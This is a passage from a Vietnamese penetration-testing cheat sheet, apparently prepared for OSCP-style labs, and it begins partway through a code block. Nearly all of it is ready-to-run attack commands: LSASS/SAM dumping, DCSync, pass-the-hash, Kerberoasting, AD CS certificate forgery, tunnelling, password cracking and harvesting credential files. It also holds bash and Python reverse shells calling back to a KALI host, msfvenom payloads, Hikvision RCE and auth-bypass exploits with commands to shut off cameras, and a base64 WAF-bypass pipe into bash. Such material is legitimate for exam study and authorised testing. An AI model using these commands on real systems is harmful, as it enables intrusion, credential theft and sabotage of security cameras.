# Dump LSASS không cần Mimikatz (tránh AV)
Get-Process lsass | Select Id   # lấy PID của LSASS
rundll32 C:\Windows\System32\comsvcs.dll, MiniDump <PID> C:\temp\lsass.dmp full
# Copy lsass.dmp về Kali và phân tích:
impacket-secretsdump -security lsass.dmp LOCAL

# SAM dump (registry offline)
reg save HKLM\SAM C:\temp\sam.hive
reg save HKLM\SYSTEM C:\temp\system.hive
# Copy về Kali:
impacket-secretsdump -sam sam.hive -system system.hive LOCAL

# DCSync — cần quyền Domain Admin hoặc replication rights
impacket-secretsdump -just-dc DOMAIN/DA_USER:PASS@DC_IP

# Credential Spray — test 1 password trên nhiều máy
netexec smb SUBNET/24 -u USER -p PASS --continue-on-success   # tiếp tục dù có thành công

# Pass-the-Hash — dùng NTLM hash thay password
evil-winrm -i IP -u Administrator -H NTLM_HASH
impacket-psexec -hashes :NTLM_HASH Administrator@IP
```

---

## 11. ACTIVE DIRECTORY

### BloodHound

```bash
# Thu thập dữ liệu từ domain
bloodhound-python -u USER -p PASS -d DOMAIN.LOCAL -ns DC_IP -c All
# -c All = collect: DCOnly, Group, LocalAdmin, RDP, PSRemote, DCOM, Trusts, ObjectProps

# Khởi động BloodHound
sudo neo4j start && bloodhound &

# Các query quan trọng nhất (theo thứ tự):
# 1. "Shortest Paths to Domain Admins"       ← BẮT ĐẦU ĐÂY
# 2. "Find Principals with DCSync Rights"    ← leo thang không cần DA
# 3. "Shortest Path from Owned Principals"   ← sau khi mark owned
# Cypher tìm Kerberoastable users:
# MATCH (u:User) WHERE u.hasspn=true RETURN u.name
```

### Kerberoast & AS-REP Roast

```bash
# Kerberoast — service account có SPN → request TGS ticket → crack offline
# TGS ticket được mã hóa bằng password của service account → crack được nếu password yếu
impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip DC_IP -request -outputfile kerb.txt
hashcat -m 13100 kerb.txt rockyou.txt

# AS-REP Roast — user không cần pre-authentication → AS-REP encrypted bằng user password
# Điều kiện: "Do not require Kerberos preauthentication" được bật trên tài khoản
impacket-GetNPUsers DOMAIN/ -dc-ip DC_IP -usersfile users.txt -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt
```

### AD CS (Active Directory Certificate Services)

**ESC1** — Template cho phép Subject Alternative Name (SAN) tùy ý → ký certificate với bất kỳ UPN nào → giả mạo Administrator

```bash
# Tìm template dễ bị khai thác
certipy find -u user@corp.local -p pass -dc-ip DC_IP -vulnerable -stdout

# Request certificate giả mạo Administrator
certipy req -u user@corp.local -p pass -ca CORP-CA \
  -template VulnerableTemplate \
  -upn administrator@corp.local -dc-ip DC_IP
# → tạo ra file administrator.pfx

# Dùng certificate để xác thực → lấy NT hash
certipy auth -pfx administrator.pfx -dc-ip DC_IP
# → Lấy được NT hash của Administrator → Pass-the-Hash ngay!

# LAPS — đọc local admin password từ LDAP attribute
netexec ldap DC_IP -u USER -p PASS --module laps
Get-ADComputer -Filter * -Properties ms-mcs-AdmPwd | Select Name,ms-mcs-AdmPwd
```

---

## 12. PIVOTING QUA 3 VÙNG

### Cấu hình proxychains

```ini
# /etc/proxychains4.conf
dynamic_chain
quiet_mode       # ẩn noise "|S-chain|..." — QUAN TRỌNG: comment ra nếu debug

[ProxyList]
socks5 127.0.0.1 1080   # Layer 1 (Vùng 2) — Chisel/SSH trên máy Pivot 1
socks5 127.0.0.1 1081   # Layer 2 (Vùng 3) — thêm khi có Pivot 2
```

### SSH Tunneling

```bash
# Local Port Forward (-L): forward port từ target về Kali
# Dùng khi cần truy cập service nội bộ từ Kali
# Cú pháp: -L LOCAL_PORT:INTERNAL_IP:INTERNAL_PORT USER@JUMP_IP
ssh -L 8080:192.168.1.100:80 user@10.10.10.5
# → Kali truy cập localhost:8080 = 192.168.1.100:80 đi qua 10.10.10.5

# Dynamic SOCKS5 (-D): tạo proxy cho proxychains
# Dùng khi cần scan/truy cập nhiều IP trong subnet nội bộ
ssh -D 1080 user@10.10.10.5    # tạo SOCKS5 trên port 1080
proxychains nmap -sT -Pn 192.168.1.0/24   # scan subnet nội bộ

# Reverse (-R): từ target tunnel về Kali (khi không SSH được vào target)
# Chạy lệnh này TRÊN TARGET:
ssh -R 4444:127.0.0.1:4444 kali@KALI_IP

# Background + persistent
ssh -D 1080 -N -f user@IP
# -N = không execute command (giữ tunnel), -f = background
```

### Chisel

```bash
# QUAN TRỌNG: 2 bên phải cùng version Chisel!
# Download: github.com/jpillora/chisel/releases

# Layer 1: Kali ← Pivot 1 (reverse SOCKS)
./chisel server -p 8989 --reverse --socks5         # [KALI] mở server, chờ agent
./chisel client KALI_IP:8989 R:1080:socks          # [PIVOT1] kết nối về Kali
# R: = reverse (agent kết nối ra ngoài thay vì Kali kết nối vào)

# Layer 2: Kali → Vùng 3 qua Pivot 1 → Pivot 2
./chisel server -p 9999 --reverse --socks5         # [PIVOT1] mở thêm server
proxychains ./chisel client PIVOT1_IP:9999 R:1081:socks   # [PIVOT2] qua proxychains

# Windows target
.\chisel.exe client KALI_IP:8989 R:1080:socks
```

### Ligolo-ng — Khuyến nghị dùng

**Ưu điểm:** Không cần proxychains, dùng tool trực tiếp như đang ở cùng mạng.

```bash
# [KALI] Chuẩn bị
sudo ip tuntap add user kali mode tun ligolo   # tạo interface mạng ảo
sudo ip link set ligolo up                     # bật interface

# [KALI] Khởi động proxy server
./proxy -selfcert -laddr 0.0.0.0:11601        # tự tạo SSL cert

# [TARGET] Agent kết nối về Kali
./agent -connect KALI_IP:11601 -ignore-cert

# [KALI Console — sau khi agent kết nối]
session         # chọn session agent
ifconfig        # xem mạng của agent (tìm subnet nội bộ)
start           # bắt đầu tunnel

# [KALI Terminal] Thêm route đến subnet nội bộ
sudo ip route add 192.168.100.0/24 dev ligolo

# Dùng tool TRỰC TIẾP — KHÔNG cần proxychains!
nmap -sT -Pn 192.168.100.10         # scan bình thường
evil-winrm -i 192.168.100.5 -u admin -p pass
```

---

## 13. CRACK PASSWORD

### Nhận dạng hash

```bash
hash-identifier <<< "HASH_HERE"   # tự nhận dạng
hashid "HASH_HERE"
hashcat "HASH_HERE"               # không có -m → tự gợi ý mode
```

### Bảng hash và ví dụ thực tế

| Ví dụ hash | Loại | hashcat -m | john --format |
|------------|------|------------|---------------|
| `8846f7eaee8fb117ad06bdd830b7586c` | NTLM | 1000 | nt |
| `jsmith::CORP:1122334455667788:aabb...:0101...` | NTLMv2 | 5600 | netntlmv2 |
| `$6$rounds=5000$saltsalt$IxDD3j...` | sha512crypt | 1800 | sha512crypt |
| `$2y$12$QjSH496pcT5CEbzjD/vtVeH...` | bcrypt | 3200 | bcrypt |
| `$krb5tgs$23$*svc_sql$CORP.LOCAL$...*$enc` | Kerberoast | 13100 | krb5tgs |
| `$krb5asrep$23$jsmith@CORP.LOCAL:enc` | AS-REP | 18200 | krb5asrep |
| `$keepass$2*31000*0*abc...*def...` | KeePass | 13400 | keepass |

### Copy phần nào để crack?

| Loại hash | Copy gì |
|-----------|---------|
| NTLM | 32 hex chars sau `:` thứ 3 trong output secretsdump |
| NTLMv2 | Nguyên cả dòng từ Responder (KHÔNG cắt bớt!) |
| sha512crypt | Từ `$6$` đến hết |
| Kerberoast | Nguyên cả dòng `$krb5tgs$...` |
| KeePass | john dùng thẳng; hashcat phải `sed` bỏ prefix `dbname:` |

```bash
# Hashcat
hashcat -m 1000  ntlm.txt rockyou.txt              # NTLM — rất nhanh
hashcat -m 5600  ntlmv2.txt rockyou.txt            # NTLMv2
hashcat -m 13100 kerb.txt rockyou.txt              # Kerberoast
hashcat -m 18200 asrep.txt rockyou.txt             # AS-REP Roast
hashcat -m 13400 keepass_clean.txt rockyou.txt     # KeePass
hashcat -m 1000  ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule  # với rules
hashcat -m 1000  ntlm.txt rockyou.txt --force       # VM không có GPU

# John the Ripper
john --wordlist=rockyou.txt hash.txt
john --format=nt --wordlist=rockyou.txt ntlm.txt
john --format=netntlmv2 --wordlist=rockyou.txt ntlmv2.txt
john --show hash.txt   # xem kết quả đã crack

# Trích xuất hash từ file
ssh2john id_rsa > id_rsa.hash && john id_rsa.hash --wordlist=rockyou.txt
zip2john file.zip > zip.hash && john zip.hash --wordlist=rockyou.txt
keepass2john db.kdbx > kp.hash
sed 's/^[^:]*://' kp.hash > kp_clean.hash   # bỏ prefix "dbname:" để dùng hashcat
hashcat -m 13400 kp_clean.hash rockyou.txt
```

---

## 14. TÌM FILE NHẠY CẢM

### Linux — Chỗ hay có nhất

```bash
# Bash history — dev hay gõ nhầm pass vào terminal
cat ~/.bash_history
cat /home/*/.bash_history 2>/dev/null
grep -i "pass\|ssh\|mysql\|curl.*-u" ~/.bash_history

# /etc/ — config hệ thống
cat /etc/mysql/debian.cnf          # MySQL user + password PLAINTEXT!
cat /etc/postfix/sasl_passwd       # SMTP relay credentials PLAINTEXT!
find /etc -name "*.conf" 2>/dev/null | xargs grep -li "password" 2>/dev/null

# Home directory — dotfiles ẩn
cat /home/*/.netrc 2>/dev/null     # FTP auto-login: machine host login USER password PASS
cat /home/*/.git-credentials 2>/dev/null  # git stored creds PLAINTEXT
cat /home/*/.ssh/id_rsa 2>/dev/null

# Web app configs
find /var/www -name "wp-config.php" | xargs grep "DB_"      # WordPress
find /var/www -name ".env" | xargs cat 2>/dev/null           # Laravel/Django/Node
find /var/www -name "database.yml" | xargs cat 2>/dev/null   # Rails
find /var/www -name "settings.py" | xargs grep -i "password" 2>/dev/null  # Django

# Process env vars — credentials passed via environment
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -i "pass\|key\|token\|secret"
```

### Platform đặc thù

```bash
# Zimbra (Mail Server)
cat /opt/zimbra/conf/localconfig.xml   # LDAP pass, MySQL pass — rất nhiều creds!
su zimbra -c "zmlocalconfig -s zimbra_ldap_password"
su zimbra -c "zmlocalconfig -s mysql_root_password"

# GitLab
cat /etc/gitlab/gitlab.rb | grep -i "password\|secret\|token"
cat /etc/gitlab/gitlab-secrets.json

# Confluence / Jira
find /opt/atlassian -name "dbconfig.xml" 2>/dev/null | xargs cat

# Zabbix
cat /etc/zabbix/zabbix_server.conf | grep -i "DBPassword"

# Grafana
cat /etc/grafana/grafana.ini | grep -i "password\|secret"
# grafana.db là SQLite: sqlite3 grafana.db "SELECT login,password FROM user"

# Ansible Vault
find / -name "*.vault" 2>/dev/null | xargs grep -l "ANSIBLE_VAULT"
cat ~/.ansible/vault_password_file 2>/dev/null   # file chứa luôn vault password!
# Crack vault:
ansible2john vault.yml > vault.hash
john --wordlist=rockyou.txt vault.hash

# Jenkins
find /var/lib/jenkins -name "credentials.xml" | xargs cat 2>/dev/null
cat /var/lib/jenkins/secrets/initialAdminPassword 2>/dev/null

# Docker registry
cat ~/.docker/config.json 2>/dev/null
# Nội dung: "auth": "dXNlcjpwYXNz" → echo "dXNlcjpwYXNz" | base64 -d → user:pass
```

### Windows — Chỗ hay có nhất

```powershell
# PowerShell history — hay nhất!
type C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# Registry AutoLogon (PLAINTEXT!)
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
# → DefaultPassword = plaintext password

# Unattend/Sysprep — Windows setup files
type C:\Windows\Panther\Unattend.xml 2>nul
# Tìm: <Password><Value>BASE64</Value> → decode ra plaintext

# FileZilla — rất hay lưu pass plaintext
type C:\Users\*\AppData\Roaming\FileZilla\sitemanager.xml 2>nul
# type=2 trong XML = plaintext password!

# WinSCP saved sessions
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s   # cả Putty

# Saved credentials
cmdkey /list   # → runas /savecred để leo thang

# Sticky Notes — user hay ghi pass ở đây!
# File là SQLite: copy về Kali → sqlite3 để đọc
```

---

## 15. PYTHON PORT SCANNER — QUA TUNNEL

**Tại sao dùng Python thay nmap qua tunnel?**
- nmap SYN scan (`-sS`) cần raw socket → không qua được SOCKS proxy
- Python `socket.connect()` = TCP connect = qua được 100%
- Ligolo-ng: không cần proxychains → chạy trực tiếp

```bash
# Cách dùng:
proxychains python3 scan.py 192.168.100.5          # top ports
proxychains python3 scan.py 192.168.100.5 1-65535  # all ports
proxychains python3 scan.py 192.168.100.5 80,443   # specific

# Ligolo-ng — không cần proxychains
python3 scan.py 192.168.100.5
```

```python
# scan.py — TCP connect scanner, 100% tương thích SOCKS proxy
import socket, sys
from concurrent.futures import ThreadPoolExecutor

TOP_PORTS = [21,22,23,25,53,80,88,110,111,135,139,143,
             389,443,445,465,587,636,993,995,1433,1521,
             2049,3306,3389,5432,5900,5985,6379,8080,
             8443,8888,9090,9200,27017]

BANNER_PORTS = {21,22,25,80,110,143,443,3306,5432,6379,8080}

def scan(host, port, timeout=2):
    try:
        s = socket.socket()
        s.settimeout(timeout)
        s.connect((host, port))
        banner = ""
        if port in BANNER_PORTS:
            try: banner = s.recv(256).decode(errors='ignore').strip()[:60]
            except: pass
        s.close()
        return port, True, banner
    except:
        return port, False, ""

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 scan.py HOST [top|1-1024|80,443]")
        sys.exit(1)
    host = sys.argv[1]
    arg  = sys.argv[2] if len(sys.argv) > 2 else "top"
    if arg == "top":
        ports = TOP_PORTS
    elif "-" in arg:
        s,e = arg.split("-"); ports = range(int(s), int(e)+1)
    else:
        ports = [int(p) for p in arg.split(",")]
    print(f"[*] Scanning {host} ({len(ports)} ports)...")
    with ThreadPoolExecutor(max_workers=min(100, len(ports))) as ex:
        results = list(ex.map(lambda p: scan(host, p), ports))
    open_ports = [(p,b) for p,ok,b in results if ok]
    if not open_ports: print("[-] No open ports found")
    for p,b in sorted(open_ports):
        print(f"[+] {p:5}/tcp  OPEN  {b}")

if __name__ == "__main__":
    main()
```

```python
# sweep.py — tìm host UP trong subnet
# proxychains python3 sweep.py 192.168.100.0/24
# proxychains python3 sweep.py 192.168.100.0/24 22,80,445
import socket, sys
from concurrent.futures import ThreadPoolExecutor
from ipaddress import IPv4Network

def probe(ip, ports, timeout=1):
    for port in ports:
        try:
            s = socket.socket()
            s.settimeout(timeout)
            s.connect((str(ip), port))
            s.close()
            return str(ip), port
        except: pass
    return None, None

def main():
    subnet = sys.argv[1] if len(sys.argv) > 1 else "192.168.1.0/24"
    ports = [int(p) for p in sys.argv[2].split(",")] if len(sys.argv) > 2 else [22,80,135,445,3389]
    hosts = list(IPv4Network(subnet, strict=False).hosts())
    print(f"[*] Sweeping {subnet} ({len(hosts)} hosts)...")
    with ThreadPoolExecutor(max_workers=50) as ex:
        results = list(ex.map(lambda ip: probe(ip, ports), hosts))
    found = [(ip,p) for ip,p in results if ip]
    if not found: print("[-] No hosts up")
    for ip,p in found:
        print(f"[+] {ip}  (port {p} open)")

if __name__ == "__main__":
    main()
```

---

## 16. REVERSE SHELL

```bash
# Listener trên Kali
nc -lvnp 4444
rlwrap nc -lvnp 4444   # thêm arrow keys + history (tiện hơn nhiều)

# Bash reverse shell (Linux)
bash -c 'bash -i >& /dev/tcp/KALI/4444 0>&1'

# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("KALI",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

# Tạo file executable
msfvenom -p linux/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f elf -o shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f exe -o shell.exe

# Nâng cấp shell lên TTY đầy đủ (Linux)
# Bước 1: Spawn bash với TTY
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Bước 2: Background shell
Ctrl+Z
# Bước 3: Cấu hình terminal
stty raw -echo; fg
# Bước 4: Set biến môi trường
export TERM=xterm
stty rows 50 columns 200
```

---

## 17. OT/ICS — TẮT CAMERA (BONUS LAB)

**Flow:** Ghép flag từ các máy → password giải nén → nhận file hướng dẫn + IP subnet mới → scan camera → khai thác → tắt 3 camera.

```bash
# Giải nén với password ghép từ flags
unzip -P "PASSWORD_GHEP" bonus.zip
7z x bonus.7z -pPASSWORD_GHEP

# Scan tìm camera — các port đặc thù
nmap -sV -p 80,443,554,8080,8554,8000,37777,34567 SUBNET/24 --open
# 554 = RTSP video stream | 8000 = Hikvision SDK | 37777 = Dahua SDK

# Nhận dạng:
# Port 8000 / /doc/page/login.asp → Hikvision
# Port 37777 / /RPC2 → Dahua

# Default credentials (thử trước tiên):
# Hikvision: admin:12345  admin:admin  admin:Admin12345
# Dahua: admin:admin  admin:(blank)  888888:888888

# Hikvision CVE-2021-36260 — Unauthenticated RCE
curl -s "http://IP/SDK/webLanguage" --data '<?xml version="1.0"?><language>$(id)</language>'

# Hikvision CVE-2017-7921 — Auth Bypass
curl "http://IP/system/deviceInfo?auth=YWRtaW46MTIZNDU="   # base64("admin:12345")

# Tắt camera — Hikvision
curl -u admin:12345 "http://IP/ISAPI/System/reboot" -X PUT   # reboot
curl -u admin:12345 "http://IP/ISAPI/Streaming/channels/101" \
  -X PUT -d '<StreamingChannel><enabled>false</enabled></StreamingChannel>'

# Tắt camera — Dahua
curl -u admin: "http://IP/cgi-bin/configManager.cgi?action=setConfig&Encode[0].Enable=false"

# Verify đã tắt
ffprobe rtsp://IP:554/stream   # → "Connection refused" = tắt thành công
```

---

## 18. CHUYỂN FILE

```bash
# Linux download
wget http://KALI/file -O /tmp/file
curl http://KALI/file -o /tmp/file
python3 -m http.server 80   # HTTP server trên Kali

# Windows download
certutil -urlcache -split -f http://KALI/file.exe C:\temp\file.exe
iwr http://KALI/file.exe -OutFile C:\temp\file.exe   # PowerShell

# SMB server — dùng khi HTTP bị chặn
impacket-smbserver share . -smb2support   # trên Kali
# Từ Windows target: copy \\KALI_IP\share\file.exe C:\temp\
```

---

## 19. KILL / RECOVERY

```bash
# Khi "port already in use" — kill process đang giữ port
fuser -k 4444/tcp      # kill tất cả trên port 4444
fuser -k 8989/tcp      # Chisel server port

# Kill theo tên process
pkill -f "chisel server"    # -f = match toàn bộ command line
pkill -9 -f chisel          # -9 = force kill không thể ignore
pgrep -a chisel             # tìm PID + command (xem trước khi kill)

# Kill SSH tunnel bị frozen
# Escape sequence: nhấn Enter → ~ → . (3 phím lần lượt)
kill $(ps aux | grep "ssh -[NfDLR]" | awk '{print $2}')

# Windows
netstat -ano | findstr :4444           # tìm PID giữ port
taskkill /F /PID 1234                  # force kill
taskkill /F /IM chisel.exe /T          # kill cả child processes

# Screen/tmux — tránh mất shell khi mạng bị ngắt
screen -S oscp_shell   # tạo session có tên
# Ctrl+A → D            detach (giữ shell sống)
screen -r oscp_shell   # reattach
tmux new -s oscp && tmux attach -t oscp
```

---

## 20. MẸO & QUICK WINS

```bash
# Default credentials — thử trước tiên luôn!
# admin:admin | admin:password | root:root
# Tomcat: tomcat:tomcat | tomcat:s3cret
# Jenkins: admin:admin  hoặc  cat /var/lib/jenkins/secrets/initialAdminPassword
# Grafana: admin:admin | GitLab: root:5iveL!fe
# Redis/MongoDB/Elasticsearch: thường không cần password!

# Web Quick Tricks
curl -H "X-Forwarded-For: 127.0.0.1" http://IP/admin    # bypass IP restriction
?admin=true | ?role=admin | ?isAdmin=1 | ?debug=1        # parameter tampering

# Encode payload bypass WAF
echo "LỆNH" | base64 -w0
# Chạy: echo BASE64 | base64 -d | bash

# GTFObins — sudo escape nhanh: https://gtfobins.github.io/
sudo find . -exec /bin/sh \;
sudo vim -c ':!/bin/bash'

# AppLocker bypass (Windows) — chạy exe từ path được whitelist
# C:\Windows\Tasks\  C:\Windows\Temp\  C:\Windows\System32\spool\drivers\color\
```

### Restricted Shell Escape (rbash)

```bash
# Dấu hiệu: "-rbash: command not allowed", PATH bị giới hạn

python3 -c 'import os; os.system("/bin/bash")'   # escape qua Python
vi                                                # → :!/bin/bash
nano                                              # → Ctrl+R → Ctrl+X → bash
ssh user@IP -t "bash --noprofile"                # escape qua SSH option

export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin   # fix PATH
```

---

## 21. LỖI PHỔ BIẾN

- SYN scan qua proxychains → dùng **-sT** (TCP connect, không dùng SYN raw)
- Ping qua proxychains → thêm **-Pn** (skip ping, dùng TCP)
- Khác version Chisel 2 bên → tunnel fail ngay lập tức
- Quên mở firewall trước khi khởi Chisel server
- Có SeImpersonatePrivilege → **GodPotato ngay!**
- Brute force quá nhiều → **account lockout!** (cẩn thận với AD)
- Quên screenshot ngay sau khi lấy flag
- Thấy card mạng thứ 2 → **pivot NGAY!**
- Bỏ qua port lạ (8080, 9000, 8888...) → check hết!
- Chuyển máy khi chưa dump xong creds → mất cơ hội spray!

---

## 22. CHECKLIST MỖI MÁY

```
[ ] nmap -p- → save → nmap -sV -sC trên ports tìm được
[ ] Với mỗi service: enum → version → searchsploit
[ ] Web: gobuster + ffuf + .git exposure + backup files
[ ] SMB: null session → list shares → đọc tất cả file
[ ] FTP: thử anonymous login
[ ] SSH: thử creds tìm được, default creds
[ ] Vào được: id → sudo -l → SUID → cron → linpeas
[ ] PrivEsc xong: dump /etc/shadow → dump creds → reuse spray
[ ] ifconfig → ip route → phát hiện subnet mới?
[ ] Subnet mới → đặt pivot NGAY (Chisel hoặc Ligolo-ng)
[ ] Pivot xong → scan subnet mới → lặp lại từ đầu
[ ] Lấy flag → screenshot NGAY (whoami && hostname && cat /proof.txt)
```
